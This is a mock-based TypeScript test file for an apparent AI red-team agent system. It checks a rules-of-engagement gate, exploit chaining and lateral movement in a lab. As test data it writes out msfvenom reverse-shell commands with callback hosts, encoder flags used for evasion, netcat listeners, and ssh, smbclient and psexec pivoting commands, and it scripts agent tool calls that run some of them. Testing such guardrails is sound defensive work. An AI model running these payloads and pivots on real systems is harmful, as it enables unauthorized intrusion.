/**
 * scripts/phase-redteam-offense.ts — Offense features (mock-based).
 *
 * Covers the four requested capabilities on top of the existing plane:
 *   recon depth / vuln discovery / exploit + payload generation /
 *   autonomous chaining + lateral movement.
 *
 *   O1  vulnerability discovery: the widened signature set recognises the
 *       lab classics (ProFTPD, Java RMI, VNC, Tomcat, PHP 5, rlogin, telnet)
 *   O2  payload generation gate: msfvenom is Tier 2; a callback host
 *       (LHOST) outside targets/callbackHosts is REFUSED; encoding /
 *       iteration (evasion) is refused outright; listeners confirm Tier 2;
 *       file writes by shell redirection never pass as Tier 0
 *   O3  lateral movement gate: ssh / smbclient // / psexec-class tools are
 *       Tier 2; out-of-scope hosts are refused; `proxychains` classifies by
 *       the wrapper, not the read-only tool inside; the
 *       `no-lateral-movement` restriction hard-blocks the lot
 *   O4  chaining rules: a completed exploit with an evidenced PoC injects
 *       post-exploit + lateral objectives (idempotent, report re-chained);
 *       a single-host RoE or the restriction suppresses lateral; no PoC
 *       means no chain
 *   O5  FULL CHAIN end-to-end: recon -> vuln-research -> exploit ->
 *       post-exploit -> lateral -> report, every command gate-checked
 *   O6  `payload` findings are accepted and severity-ordered in the report
 *
 * Run: npx tsx scripts/phase-redteam-offense.ts   (exit 0 = green)
 */

import * as assert from 'node:assert';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';

import { createRedTeamPlane } from '../src/agent/redteam';
import { scanFindings } from '../src/agent/redteam/vulnresearch/pipeline';
import { expandAfterExploit } from '../src/agent/redteam/orchestration/expansion';
import { evaluateCommand } from '../src/agent/redteam/guardrails/roeGate';
import { ScriptedModelClient } from '../src/agent/redteam/specialists/modelClient';
import { MockExecutor, MOCK_LAB_NMAP } from '../src/agent/redteam/executor/mockExecutor';
import { AutoApproveAuthority } from '../src/agent/redteam/guardrails/hitl';
import { validatePlan } from '../src/agent/redteam/orchestration/opplan';
import { createAuthorizedEngagementDraft, createLabEngagementDraft, createVsftpdDemoDraft } from '../src/agent/redteam/orchestration/planner';
import { sortedFindings as severityOrder } from '../src/agent/redteam/reporting';
import type { AcceptanceVerifier } from '../src/agent/redteam/orchestration/orchestrator';
import type { Engagement, Finding, Objective, RoE } from '../src/agent/redteam/types';

let passed = 0;
let failed = 0;
const failures: string[] = [];

async function check(name: string, fn: () => Promise<void> | void): Promise<void> {
  try {
    await fn();
    passed++;
    console.log(`  + ${name}`);
  } catch (err) {
    failed++;
    const message = err instanceof Error ? err.message : String(err);
    failures.push(`${name}: ${message}`);
    console.log(`  x ${name}\n      ${message}`);
  }
}

class FixedVerifier implements AcceptanceVerifier {
  async verify(): Promise<{ met: boolean; evidence: string }> {
    return { met: true, evidence: 'scripted: criteria met' };
  }
}

function tempRoot(label: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), `krisha-off-${label}-`));
}

function labRoE(overrides: Partial<RoE> = {}): RoE {
  return {
    targets: ['192.168.56.0/24'],
    restrictions: ['no-persistence', 'no-dos', 'no-exfil', 'lab-only'],
    restrictionsNotes: [],
    successCriteria: [],
    lab: true,
    chaining: 'full',
    ...overrides,
  };
}

function gate(command: string, roe: RoE = labRoE(), confirmed: string[] = []) {
  return evaluateCommand(command, { roe, confirmedCategories: confirmed });
}

function serviceFinding(label: string, detail: string): Finding {
  return { id: `f-${label}`, engagementId: 'e', kind: 'service', label, detail, target: '192.168.56.20', createdAt: 't', createdBy: 'scout' };
}

function exploitObjective(): Objective {
  return {
    id: 'exploit-abc123', phase: 'ACTION', title: 'Exploit: vsftpd backdoor',
    instruction: 'x', mitreAttackIds: ['T1190'], dependsOn: ['vuln-research'],
    acceptanceCriteria: ['PoC'], state: 'complete', maxSpecialistRuns: 2, runsConsumed: 1, specialist: 'wraith',
  };
}

function pocFinding(target: string): Finding {
  return { id: 'poc-1', engagementId: 'e', kind: 'poc', label: 'root shell', detail: 'uid=0', target, createdAt: 't', createdBy: 'wraith' };
}

function reportObjective(): Objective {
  return {
    id: 'report-final', phase: 'REPORT', title: 'Report', instruction: 'x', mitreAttackIds: [],
    dependsOn: ['recon-initial'], acceptanceCriteria: ['report'], state: 'pending', maxSpecialistRuns: 2, runsConsumed: 0, specialist: 'scribe',
  };
}

function engagementWith(objectives: Objective[], roe: RoE = labRoE()): Engagement {
  return {
    id: 'eng-test', title: 't', createdAt: 't', updatedAt: 't', status: 'active', roe, objectives,
    confirmedCategories: ['recon-network'],
  };
}

async function main(): Promise<void> {
  console.log('\nKrisha Red Team Plane — Offense features\n========================================\n');

  // ------------------------------------------------------------------- O1
  await check('O1 vulnerability discovery: widened signature set covers the lab classics', () => {
    const candidates = scanFindings([
      serviceFinding('21/tcp ProFTPD 1.3.1', 'ftp banner'),
      serviceFinding('1099/tcp Java RMI registry', 'rmi'),
      serviceFinding('5900/tcp VNC (protocol 3.3) RealVNC 4.1.1', 'vnc'),
      serviceFinding('8180/tcp Apache Tomcat/Coyote JSP engine 1.1 examples', 'http'),
      serviceFinding('23/tcp telnetd', 'telnet'),
      serviceFinding('513/tcp rlogin', 'r-services'),
      serviceFinding('80/tcp PHP/5.2.4', 'x-powered-by'),
    ]);
    const names = candidates.map((c) => c.signature).join(' | ');
    for (const expected of ['ProFTPD 1.3.1', 'Java RMI', 'VNC 4.1.1', 'Tomcat', 'telnetd', 'rlogin', 'PHP 5.x']) {
      assert.ok(names.includes(expected), `signature matched: ${expected} (got: ${names})`);
    }
    const proftpd = candidates.find((c) => c.signature.includes('ProFTPD'))!;
    assert.strictEqual(proftpd.cve, 'CVE-2010-3903');
    assert.strictEqual(proftpd.severity, 'critical');
    // A signature match is ONLY a candidate — never a confirmed vuln by itself
    assert.ok(candidates.every((c) => !('verdict' in c)), 'scanner output stays at candidate stage');
  });

  // ------------------------------------------------------------------- O2
  await check('O2 payload generation: Tier 2, callback host must be approved, evasion refused', () => {
    const gen = (lhost: string, extra = '') =>
      `msfvenom -p linux/x86/shell_reverse_tcp LHOST=${lhost} LPORT=4444 -f elf -o payloads/shell.elf${extra}`;

    const inScope = gate(gen('192.168.56.10'));
    assert.strictEqual(inScope.decision, 'confirm', 'in-scope callback host reaches Tier 2');
    assert.strictEqual(inScope.tier, 2, 'operator confirms EVERY generation command');
    assert.strictEqual(inScope.category, 'exploit-network');

    const outside = gate(gen('203.0.113.9'));
    assert.strictEqual(outside.decision, 'refuse', 'payload calling back to an unapproved host is refused');
    assert.ok(outside.reasons.some((r) => r.includes('callback host')), `reason names the callback host (got ${outside.reasons})`);

    const viaCallback = gate(gen('10.10.10.5'), labRoE({ callbackHosts: ['10.10.10.5'] }));
    assert.strictEqual(viaCallback.decision, 'confirm', 'an approved callbackHosts entry passes the callback rule');

    const declaredOnly = gate(gen('10.10.10.6'), labRoE({ callbackHosts: ['10.10.10.5'] }));
    assert.strictEqual(declaredOnly.decision, 'refuse', 'a sibling of an approved callback host is still refused');

    for (const evasion of ['-e x86/shikata_ga_nai', '-i 5', 'ENCODING=x86/shikata_ga_nai']) {
      const d = gate(gen('192.168.56.10', ` ${evasion}`));
      assert.strictEqual(d.decision, 'refuse', `evasion flag refused: ${evasion}`);
      assert.ok(d.reasons.some((r) => r.includes('evasion')), `reason names evasion (got ${d.reasons})`);
    }

    // Listeners bind locally (no target) but are state-changing: Tier 2, not fail-closed refuse
    for (const listener of ['nc -lvnp 4444', 'ncat -l -p 4444 --allow 192.168.56.0/24']) {
      const d = gate(listener);
      assert.strictEqual(d.decision, 'confirm', `${listener} -> confirm`);
      assert.strictEqual(d.tier, 2);
      assert.strictEqual(d.category, 'listener');
    }

    // Hand-written payloads: a file write is never a Tier-0 "local utility"
    for (const write of [
      "echo 'import socket' > shell.py",
      "cat > /tmp/x.sh <<EOF\nid\nEOF",
      "printf 'x' | tee payload.bin",
    ]) {
      const d = gate(write);
      assert.strictEqual(d.decision, 'refuse', `file write refused: ${write.slice(0, 24)}`);
    }
    // ... while genuinely read-only local commands still pass untouched
    assert.strictEqual(gate('whoami').decision, 'allow');
    assert.strictEqual(gate('ls -la payloads').decision, 'allow');
  });

  // ------------------------------------------------------------------- O3
  await check('O3 lateral movement: Tier 2 for approved hosts, refused elsewhere, restriction honored', () => {
    const ssh = gate('ssh -o StrictHostKeyChecking=no user@192.168.56.21 id');
    assert.strictEqual(ssh.decision, 'confirm');
    assert.strictEqual(ssh.tier, 2, 'lateral movement is confirmed every time');
    assert.strictEqual(ssh.category, 'lateral-movement');

    for (const cmd of [
      'ssh user@10.1.1.1 id',
      'sshpass -p lab ssh user@example.com id',
      'smbclient //203.0.113.5/public',
      'proxychains nmap -sV 198.51.100.7',
      'psexec.py admin:lab@8.8.8.8',
    ]) {
      const d = gate(cmd);
      assert.strictEqual(d.decision, 'refuse', `out-of-scope host refused: ${cmd}`);
    }

    // The wrapper decides the class: proxychains-wrapped recon is NOT Tier 0
    const wrapped = gate('proxychains nmap -sV 192.168.56.21', labRoE(), ['recon-network']);
    assert.strictEqual(wrapped.tier, 2, 'proxychains nmap stays Tier 2 even with recon pre-confirmed');
    assert.strictEqual(wrapped.category, 'lateral-movement');

    // Read-only share listing keeps its recon classification
    const list = gate('smbclient -L 192.168.56.22', labRoE(), ['recon-service']);
    assert.strictEqual(list.decision, 'allow', 'smbclient -L is read-only recon');
    const share = gate('smbclient //192.168.56.22/public');
    assert.strictEqual(share.tier, 2, 'opening a share is remote-service access');

    // RoE restriction: the operator can forbid lateral movement entirely
    const blocked = labRoE({ restrictions: [...labRoE().restrictions, 'no-lateral-movement'] });
    for (const cmd of ['ssh user@192.168.56.21 id', 'smbclient //192.168.56.22/public', 'proxychains curl http://192.168.56.22']) {
      const d = gate(cmd, blocked);
      assert.strictEqual(d.decision, 'refuse', `restriction blocks: ${cmd}`);
      assert.ok(d.reasons.some((r) => r.includes('no-lateral-movement')));
    }
  });

  // ------------------------------------------------------------------- O4
  await check('O4 chaining rules: exploit completion injects post-exploit + lateral, bounded and idempotent', () => {
    const exploit = exploitObjective();
    const report = reportObjective();
    const base = engagementWith([exploit, report]);

    const injected = expandAfterExploit(base, exploit, [pocFinding('192.168.56.20')]);
    assert.deepStrictEqual(injected.map((o) => o.id), ['post-exploit-abc123', 'lateral-abc123'], 'one post-exploit + one lateral objective');
    assert.ok(injected.every((o) => o.specialist === 'shade'), 'Shade runs both');
    assert.deepStrictEqual(injected[0].dependsOn, ['exploit-abc123'], 'post-exploit depends on the exploit');
    assert.deepStrictEqual(injected[1].dependsOn, ['post-exploit-abc123'], 'lateral depends on the post-exploit survey');
    assert.ok(report.dependsOn.includes('lateral-abc123'), 'report re-chained behind the whole chain');
    assert.ok(validatePlan([{ ...exploit, dependsOn: [] }, ...injected]).ok, 'exploit -> post-exploit -> lateral chain validates');

    // Idempotent: nothing is injected twice
    const again = expandAfterExploit(engagementWith([exploit, ...injected, report]), exploit, [pocFinding('192.168.56.20')]);
    assert.strictEqual(again.length, 0, 'no duplicate injection');

    // Single-host RoE: there is nowhere to move laterally
    const single = expandAfterExploit(engagementWith([exploit, report], labRoE({ targets: ['192.168.56.20/32'] })), exploit, [pocFinding('192.168.56.20')]);
    assert.deepStrictEqual(single.map((o) => o.id), ['post-exploit-abc123'], 'lateral suppressed for a one-address RoE');

    // Restriction: no lateral even with room
    const restricted = labRoE({ restrictions: [...labRoE().restrictions, 'no-lateral-movement'] });
    const noLateral = expandAfterExploit(engagementWith([exploit, report], restricted), exploit, [pocFinding('192.168.56.20')]);
    assert.deepStrictEqual(noLateral.map((o) => o.id), ['post-exploit-abc123'], 'restriction suppresses lateral');

    // No evidenced PoC (or a PoC on a host that left scope): no chain at all
    assert.strictEqual(expandAfterExploit(base, exploit, []).length, 0, 'no PoC -> no chain');
    assert.strictEqual(expandAfterExploit(base, exploit, [pocFinding('10.9.9.9')]).length, 0, 'out-of-scope PoC -> no chain');

    // Chaining is opt-in: an RoE that never said so never grows the plan
    const unset = { ...labRoE(), chaining: undefined };
    assert.strictEqual(expandAfterExploit(engagementWith([exploit], unset), exploit, [pocFinding('192.168.56.20')]).length, 0, 'unset chaining -> no chain');
    const explicitNone = expandAfterExploit(engagementWith([exploit], labRoE({ chaining: 'none' })), exploit, [pocFinding('192.168.56.20')]);
    assert.strictEqual(explicitNone.length, 0, 'chaining: none -> no chain');
    const surveyOnly = expandAfterExploit(engagementWith([exploit], labRoE({ chaining: 'survey' })), exploit, [pocFinding('192.168.56.20')]);
    assert.deepStrictEqual(surveyOnly.map((o) => o.id), ['post-exploit-abc123'], 'chaining: survey -> post-exploit only');

    // Only exploit objectives chain
    const notExploit = { ...exploit, id: 'vuln-research' };
    assert.strictEqual(expandAfterExploit(base, notExploit, [pocFinding('192.168.56.20')]).length, 0);
  });

  // ------------------------------------------------------------------- O5
  await check('O5 FULL CHAIN e2e: recon -> vuln-research -> exploit -> post-exploit -> lateral -> report', async () => {
    const root = tempRoot('chain');
    const client = new ScriptedModelClient([
      // Scout: recon with target-bound evidence
      { functionCalls: [{ name: 'rt_exec', args: { command: 'nmap -sV 192.168.56.20', target: '192.168.56.20' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'host', label: '192.168.56.20 alive', detail: 'responded', target: '192.168.56.20' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'service', label: '21/tcp vsftpd 2.3.4', detail: 'ftp banner with version', target: '192.168.56.20' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'service', label: '22/tcp OpenSSH 9.6p1', detail: 'ssh banner', target: '192.168.56.20' } }] },
      { functionCalls: [{ name: 'rt_objective_done', args: { summary: 'recon complete' } }] },
      // Vuln-research: the pipeline runs in the hook
      { functionCalls: [{ name: 'rt_objective_done', args: { summary: 'pipeline done' } }] },
      // Wraith: exploit; generates a lab payload through msfvenom (gate-checked) and proves the PoC
      { functionCalls: [{ name: 'rt_load_skill', args: { name: 'payload-generation' } }] },
      { functionCalls: [{ name: 'rt_exec', args: { command: 'msfvenom -p linux/x86/shell_reverse_tcp LHOST=192.168.56.10 LPORT=4444 -f elf -o payloads/shell.elf' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'payload', label: 'Payload: linux/x86 reverse shell (elf)', detail: 'msfvenom, callback 192.168.56.10:4444, 1 file', target: '192.168.56.20' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'poc', label: 'vsftpd root shell', detail: 'demonstrated RCE', target: '192.168.56.20' } }] },
      { functionCalls: [{ name: 'rt_objective_done', args: { summary: 'PoC demonstrated' } }] },
      // Shade: post-exploit survey (injected)
      { functionCalls: [{ name: 'rt_load_skill', args: { name: 'post-exploit-linux-privesc' } }] },
      { functionCalls: [{ name: 'rt_exec', args: { command: 'uname -a' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'note', label: 'Foothold identity: uid=1001', detail: 'id output', target: '192.168.56.20' } }] },
      { functionCalls: [{ name: 'rt_objective_done', args: { summary: 'survey complete' } }] },
      // Shade: lateral movement (injected)
      { functionCalls: [{ name: 'rt_load_skill', args: { name: 'lateral-movement' } }] },
      { functionCalls: [{ name: 'rt_exec', args: { command: 'ssh user@192.168.56.21 id', target: '192.168.56.21' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'poc', label: 'Access: user@192.168.56.21 via ssh', detail: 'id output on second host', target: '192.168.56.21' } }] },
      { functionCalls: [{ name: 'rt_objective_done', args: { summary: 'lateral access proven' } }] },
      // Scribe
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'note', label: 'Engagement report', detail: 'narrative' } }] },
      { functionCalls: [{ name: 'rt_record_finding', args: { kind: 'note', label: 'Vaccine checklist', detail: 'patch vsftpd' } }] },
      { functionCalls: [{ name: 'rt_objective_done', args: { summary: 'done' } }] },
    ]);
    const events: string[] = [];
    const plane = createRedTeamPlane({
      storeRoot: root, client,
      executor: new MockExecutor([
        { match: /nmap|msfconsole/, output: MOCK_LAB_NMAP },
        { match: /msfvenom/, output: 'Payload size: 150 bytes\nSaved as: payloads/shell.elf' },
        { match: /ssh /, output: 'uid=1000(user) gid=1000(user)' },
      ]),
      authority: new AutoApproveAuthority(), verifier: new FixedVerifier(),
      eventSink: { emit: (e) => events.push(e.name) },
    });
    const draft = await plane.createLabEngagement({ title: 'Full chain', targets: ['192.168.56.0/24'] } as never);
    const engagement: Engagement = {
      ...draft,
      objectives: [
        { ...draft.objectives[0] },
        {
          id: 'vuln-research', phase: 'INITIAL_ACCESS', title: 'Vulnerability research pipeline',
          instruction: 'Run the five-stage pipeline.', specialist: 'scout', mitreAttackIds: ['T1190'], dependsOn: ['recon-initial'],
          acceptanceCriteria: ['Pipeline adjudication complete'], state: 'pending', maxSpecialistRuns: 2, runsConsumed: 0,
        },
      ],
    };
    engagement.objectives.push({
      ...engagement.objectives[engagement.objectives.length - 1],
      id: 'report-final', phase: 'REPORT', dependsOn: ['recon-initial', 'vuln-research'],
    });
    await plane.store.save(engagement);
    await plane.approve(engagement.id, 'approve');
    await plane.start(engagement.id);

    const final = (await plane.getEngagement(engagement.id))!;
    assert.strictEqual(final.status, 'complete', `complete (got ${final.status}; objectives: ${final.objectives.map((o) => `${o.id}=${o.state}`).join(', ')})`);
    assert.strictEqual(final.objectives.length, 6, `plan grew 3 -> 6 (got ${final.objectives.length})`);
    const report = final.objectives.find((o) => o.phase === 'REPORT')!;
    assert.ok(report.dependsOn.some((d) => d.startsWith('lateral-')), 'report waits for the whole chain');
    const chainIds = final.objectives.map((o) => o.id).join(', ');
    assert.ok(/exploit-\w+, post-exploit-\w+, lateral-\w+/.test(chainIds), `chain injected in order (got ${chainIds})`);
    assert.ok(final.objectives.every((o) => o.state === 'complete'), 'every objective in the chain completed');
    assert.ok(events.includes('REDTEAM_OFFENSE_EXPANDED'), 'chaining event emitted');
    assert.ok(client.allRequestsContain('no-persistence'), 'L5 context re-injected on every model turn across the chain');

    const findings = await plane.findings(engagement.id);
    assert.ok(findings.some((f) => f.kind === 'payload'), 'payload finding recorded');
    assert.ok(findings.some((f) => f.kind === 'poc' && f.target === '192.168.56.21'), 'lateral access bound to the second host');
    assert.ok(findings.filter((f) => f.kind === 'poc').every((f) => f.target && f.target.startsWith('192.168.56.')), 'every PoC is bound to an approved host');
  });

  await check('O4b chaining is opt-in by draft type: lab chains, demo and non-lab do not', async () => {
    const lab = createLabEngagementDraft({ title: 'lab', targets: ['192.168.56.0/24'] });
    assert.strictEqual(lab.roe.chaining, 'full', 'lab engagements chain by default');
    const demo = createVsftpdDemoDraft('192.168.56.20');
    assert.strictEqual(demo.roe.chaining, 'none', 'the proof-only demo does not chain');
    const auth = { reference: 'SOW-1', scopeDocument: 'C:/scope.pdf', approvedAt: new Date().toISOString() };
    const nonLab = createAuthorizedEngagementDraft({ title: 'auth', targets: ['203.0.113.10'], authorization: auth });
    assert.strictEqual(nonLab.roe.chaining, 'none', 'a non-lab engagement never grows the plan unless opted in');
    const nonLabOptIn = createAuthorizedEngagementDraft({ title: 'auth', targets: ['203.0.113.10'], authorization: auth, chaining: 'survey' });
    assert.strictEqual(nonLabOptIn.roe.chaining, 'survey', 'an authorized engagement chains only as far as the operator asked');
    // Callback hosts flow from the planner into the RoE the gate reads
    const cb = createLabEngagementDraft({ title: 'cb', targets: ['192.168.56.0/24'], callbackHosts: ['10.10.10.5'] });
    assert.deepStrictEqual(cb.roe.callbackHosts, ['10.10.10.5']);
  });

  // ------------------------------------------------------------------- O6
  await check('O6 payload findings: accepted by rt_record_finding and severity-ordered', async () => {
    const plane = createRedTeamPlane({
      storeRoot: tempRoot('payload'), client: new ScriptedModelClient([]),
      executor: new MockExecutor(), authority: new AutoApproveAuthority(), verifier: new FixedVerifier(),
    });
    const draft = await plane.createLabEngagement({ title: 'kinds', targets: ['192.168.56.0/24'] } as never);
    const f = await plane.store.addFinding(draft.id, { kind: 'payload', label: 'Payload: x', detail: 'd', target: '192.168.56.20', createdBy: 'wraith' });
    assert.strictEqual(f.kind, 'payload');
    const mk = (kind: Finding['kind']): Finding => ({ ...f, kind });
    const ordered = severityOrder([mk('note'), mk('cred'), mk('payload'), mk('vuln'), mk('poc')]).map((x) => x.kind);
    assert.deepStrictEqual(ordered, ['vuln', 'poc', 'payload', 'cred', 'note'], 'payload ranks between PoC and credential findings');
  });

  console.log(`\n  ${passed} passed, ${failed} failed\n`);
  if (failed > 0) {
    console.log('FAILURES:');
    for (const f of failures) console.log(`  - ${f}`);
    process.exit(1);
  }
  console.log('Offense features verified: deep recon + widened vuln discovery, gate-bound payload');
  console.log('generation, autonomous chaining and allowlist-bound lateral movement.\n');
  process.exit(0);
}

void main();
